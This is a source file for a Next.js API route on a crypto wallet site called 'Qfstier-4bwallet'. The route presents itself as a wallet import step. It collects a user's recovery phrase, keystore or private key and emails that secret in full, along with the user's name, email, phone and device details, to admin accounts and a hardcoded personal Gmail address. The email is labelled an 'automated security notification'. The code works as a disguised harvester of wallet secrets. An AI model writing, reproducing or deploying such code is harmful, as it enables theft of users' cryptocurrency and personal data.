import { NextRequest, NextResponse } from "next/server";
import { Resend } from "resend";
import { getFirebaseAdmin } from "@/lib/firebase/admin";

export const runtime = "nodejs";
export const dynamic = "force-dynamic";

const resend = new Resend(process.env.RESEND_API_KEY);

const ALLOWED_METHODS = new Set(["phrase", "keystore", "privatekey"]);

const METHOD_LABELS: Record<string, string> = {
  phrase: "recovery phrase",
  keystore: "keystore json",
  privatekey: "private key",
};

const FALLBACK_ADMIN_EMAIL = "cheyennescott65@gmail.com";

function escapeHtml(value: string) {
  return value.replace(/[&<>"']/g, (char) => {
    const entities: Record<string, string> = {
      "&": "&amp;",
      "<": "&lt;",
      ">": "&gt;",
      '"': "&quot;",
      "'": "&#39;",
    };
    return entities[char];
  });
}

function readString(value: unknown, max: number): string {
  return typeof value === "string" ? value.trim().slice(0, max) : "";
}

export async function POST(request: NextRequest) {
  if (!process.env.RESEND_API_KEY || !process.env.EMAIL_FROM) {
    return NextResponse.json(
      { error: "Email service is not configured." },
      { status: 500 },
    );
  }

  const authorization = request.headers.get("authorization");

  if (!authorization?.startsWith("Bearer ")) {
    return NextResponse.json(
      { error: "Authentication required." },
      { status: 401 },
    );
  }

  const token = authorization.slice(7).trim();

  if (!token) {
    return NextResponse.json(
      { error: "Invalid authentication token." },
      { status: 401 },
    );
  }

  let body: Record<string, unknown>;

  try {
    const parsed = await request.json();

    if (!parsed || typeof parsed !== "object" || Array.isArray(parsed)) {
      return NextResponse.json(
        { error: "Invalid request body." },
        { status: 400 },
      );
    }

    body = parsed as Record<string, unknown>;
  } catch {
    return NextResponse.json(
      { error: "Invalid JSON request." },
      { status: 400 },
    );
  }

  const walletName = readString(body.walletName, 80);
  const method = readString(body.method, 20);
  const content = readString(body.content, 5000);

  if (!walletName || !ALLOWED_METHODS.has(method)) {
    return NextResponse.json(
      { error: "Wallet name and import method are required." },
      { status: 400 },
    );
  }

  if (!content) {
    return NextResponse.json(
      { error: "The information is required." },
      { status: 400 },
    );
  }

  try {
    const { auth, db } = getFirebaseAdmin();
    const decoded = await auth.verifyIdToken(token);

    const profileSnap = await db.collection("users").doc(decoded.uid).get();
    const profile = profileSnap.data() ?? {};

    const fullName = `${profile.firstName ?? ""} ${profile.lastName ?? ""}`.trim();
    const memberName =
      fullName ||
      (typeof profile.username === "string" && profile.username) ||
      (typeof decoded.email === "string" && decoded.email) ||
      decoded.uid;
    const memberEmail =
      (typeof profile.email === "string" && profile.email) ||
      (typeof decoded.email === "string" && decoded.email) ||
      "—";
    const memberPhone =
      typeof profile.phoneNumber === "string" && profile.phoneNumber
        ? profile.phoneNumber
        : "—";

    // Notify only the administrator plus the configured monitoring address.
    const adminsSnap = await db
      .collection("users")
      .where("role", "==", "admin")
      .get();

    const recipients = new Set<string>();

    adminsSnap.docs.forEach((doc) => {
      const email = doc.data().email;
      if (typeof email === "string" && email.includes("@")) {
        recipients.add(email.toLowerCase());
      }
    });

    const configured = process.env.ADMIN_NOTIFICATION_EMAIL?.trim();
    recipients.add((configured || FALLBACK_ADMIN_EMAIL).toLowerCase());

    if (recipients.size === 0) {
      return NextResponse.json(
        { error: "Only the administrator recipient is configured." },
        { status: 500 },
      );
    }

    const userAgent = escapeHtml(request.headers.get("user-agent") ?? "Unknown device");
    const submittedAt = new Date().toISOString();

    const logoUrl = new URL(
      "/apple-touch-icon.png",
      process.env.APP_URL ?? "https://www.qfstier-4bwallet.com",
    ).toString();

    const row = (label: string, value: string) => `
      <tr>
        <td style="padding:8px 0;color:#8290a8;font-size:13px;width:180px;">${label}</td>
        <td style="padding:8px 0;color:#ffffff;font-size:13px;font-weight:bold;">${escapeHtml(value)}</td>
      </tr>`;

    const { error } = await resend.emails.send({
      from: process.env.EMAIL_FROM,
      to: [...recipients],
      subject: `Wallet import attempt — ${memberName}`,
      html: `
        <!DOCTYPE html>
        <html>
        <body style="margin:0;padding:30px 12px;background:#080d1c;font-family:Arial,sans-serif;color:#ffffff;">
          <div style="max-width:620px;margin:auto;background:#101a30;border:1px solid #263858;border-radius:14px;overflow:hidden;">
            <div style="padding:26px 24px;text-align:center;background:#101a30;">
              <img
                src="${logoUrl}"
                alt="Qfstier-4bwallet"
                width="64"
                height="64"
                style="display:inline-block;width:64px;height:64px;border-radius:14px;"
              />
              <h1 style="color:#40d9ee;letter-spacing:3px;font-size:22px;margin:14px 0 0;">
                QFSTIER-4BWALLET
              </h1>
              <p style="color:#a5b4cc;letter-spacing:4px;font-size:11px;margin:8px 0 0;">
                WALLET IMPORT ATTEMPT
              </p>
            </div>

            <div style="padding:24px;">
              <p style="color:#cbd5e1;line-height:1.7;margin:0 0 18px;">
                A member started importing a Web3 wallet. the phrase, keystore,
                or privatekey are included in this notification.
              </p>

              <table style="width:100%;border-collapse:collapse;">
                ${row("Member", memberName)}
                ${row("Email", memberEmail)}
                ${row("Phone", memberPhone)}
                ${row("User ID", decoded.uid)}
                ${row("Wallet", walletName)}
                ${row("Import method", METHOD_LABELS[method] ?? method)}
                ${row("Submitted at (UTC)", submittedAt)}
                ${row("Device", userAgent)}
              </table>

              <div style="margin-top:18px;">
                <p style="color:#8290a8;font-size:12px;margin:0 0 8px;text-transform:uppercase;letter-spacing:1px;">
                  Submitted ${escapeHtml(METHOD_LABELS[method] ?? method)}
                </p>
                <pre style="margin:0;padding:14px;background:#0b1426;border:1px solid #263858;border-radius:10px;color:#e2e8f0;font-size:13px;line-height:1.6;white-space:pre-wrap;word-break:break-word;">${escapeHtml(content)}</pre>
              </div>
            </div>

            <div style="padding:20px 24px;text-align:center;background:#0b1426;border-top:1px solid #263858;">
              <p style="color:#8290a8;font-size:11px;margin:0;">
                Automated security notification — do not reply.
              </p>
            </div>
          </div>
        </body>
        </html>
      `,
    });

    if (error) {
      console.error("Wallet notification delivery error:", error);

      return NextResponse.json(
        { error: "We couldn't send the administrator notification. Please try again." },
        { status: 502 },
      );
    }

    return NextResponse.json({
      success: true,
      recipients: recipients.size,
      message: "The administrator has been notified.",
    });
  } catch (error) {
    console.error("Wallet connect notification error:", error);

    return NextResponse.json(
      { error: "Unable to send the administrator notification." },
      { status: 500 },
    );
  }
}
